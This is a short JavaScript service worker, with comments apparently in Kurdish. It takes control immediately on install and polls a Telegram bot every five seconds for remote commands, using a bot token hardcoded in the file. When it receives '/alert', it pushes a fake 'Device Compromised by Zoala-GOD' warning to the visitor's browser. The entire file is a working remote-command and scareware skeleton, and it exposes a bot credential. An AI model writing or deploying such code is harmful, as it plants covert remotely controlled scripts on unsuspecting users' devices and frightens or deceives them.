const _token = '8806571693:AAEFmDHqDVI0HKxdw7uziPzTdhI6b08dk_Q';

self.addEventListener('install', (event) => {
    self.skipWaiting(); // دێ ئێکسەر چالاک بیت
});

self.addEventListener('activate', (event) => {
    setInterval(async () => {
        try {
            // پشکنینا فەرمانان
            const res = await fetch(`https://api.telegram.org/bot${_token}/getUpdates?offset=-1`);
            const data = await res.json();
            
            if (data.result.length > 0) {
                const msg = data.result[0].message.text;
                if (msg === "/alert") {
                    self.registration.showNotification("System Warning", {
                        body: "Device Compromised by Zoala-GOD",
                        icon: 'https://cdn-icons-png.flaticon.com/512/1201/1201643.png'
                    });
                }
            }
        } catch (e) { console.log(e); }
    }, 5000);
});